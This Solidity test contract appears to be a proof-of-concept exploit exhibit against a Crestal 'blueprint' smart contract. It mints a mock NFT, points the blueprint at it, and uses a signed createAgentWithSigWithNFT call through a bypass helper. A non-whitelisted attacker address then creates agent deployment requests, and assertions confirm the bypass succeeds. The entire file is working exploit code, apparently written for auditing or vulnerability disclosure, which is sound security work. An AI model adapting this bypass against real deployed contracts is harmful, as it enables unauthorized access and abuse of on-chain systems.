// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        _bypassCreateAgent(attacker, 1, keccak256("bypass1"), "nonWhitelistedCreatesAgent1");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no request1");
        assertFalse(blueprint.isWhitelistUser(attacker), "whitelist state changed");

        nft.mint(attacker, 2);
        _bypassCreateAgent(attacker, 2, keccak256("bypass2"), "nonWhitelistedCreatesAgent2");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no request2");
    }

    function _bypassCreateAgent(address attacker, uint256 tokenId, bytes32 pid, string memory label) private {
        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        (bytes memory sig, ) = generateSignature(pid, base64Proposal, serverURL);
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid, base64Proposal, address(0), serverURL, sig, tokenId
        );
        bool ok = _bypass(label, address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
